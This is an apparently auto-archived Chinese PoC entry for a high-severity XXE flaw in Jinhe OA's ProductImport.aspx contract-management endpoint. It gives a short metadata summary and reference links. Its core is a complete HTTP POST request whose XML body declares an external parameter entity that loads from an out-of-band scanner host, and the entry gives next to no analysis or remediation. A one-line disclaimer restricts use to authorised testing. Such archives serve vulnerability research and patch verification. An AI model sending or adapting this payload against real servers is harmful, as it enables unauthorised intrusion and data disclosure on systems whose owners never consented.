---
title: 金和OA ProductImport.aspx XXE漏洞
cve: ''
severity: 高危
type: XML 外部实体注入
vendor: 金和
product: 金和OA
published: '2025-12-23'
poc: Public
language: http
source: https://vip.vulbox.com/detail/2003350550111981568
biupoc_url: https://poc.biu.life/ti/fM8xF5CIWwwQcGAzC1zWpy5Fjr6IQbFx1_NVKHsFnnNce_t6qdJ8I3-Pl8K8O8YMLzaeXtHuGdQ8NHz4rQo
references:
- https://mrxn.net/jswz/jhsoft-ContractManagement-ProductImport-xxe.html
- https://mrxn.net/tag/XXE
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA-C6%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ActionDataSet%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/tag/web%E5%AE%89%E5%85%A8/page/7
- https://www.yingjikeji.cn/sys-nd/667.html
---

# 金和OA ProductImport.aspx XXE漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fM8xF5CIWwwQcGAzC1zWpy5Fjr6IQbFx1_NVKHsFnnNce_t6qdJ8I3-Pl8K8O8YMLzaeXtHuGdQ8NHz4rQo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML 外部实体注入
- **影响产品**：金和OA
- **收录日期**：2025-12-23
- **PoC 状态**：Public

## 描述

金和OA ProductImport.aspx XXE漏洞

## PoC

```http
POST /c6/JHSoft.Web.ContractManagement/Importing/ProductImport.aspx/ HTTP/1.1
Host: 
Content-Type: application/xml
Content-Length: 136
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/97.0.2471.127 Safari/537.36
Connection: close
Accept-Encoding: gzip

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY % remote SYSTEM "http://SaA0NB.scanner.ylkqzvg.sbs">
%remote;]>
<root/>
```

独立文件：[`pocs/2025/2025_金和oa-productimport-aspx-xxe漏洞.http`](../../pocs/2025/2025_金和oa-productimport-aspx-xxe漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/2003350550111981568
- https://mrxn.net/jswz/jhsoft-ContractManagement-ProductImport-xxe.html
- https://mrxn.net/tag/XXE
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%87%91%E5%92%8COA/%E9%87%91%E5%92%8COA-C6%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ActionDataSet%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/tag/web%E5%AE%89%E5%85%A8/page/7
- https://www.yingjikeji.cn/sys-nd/667.html
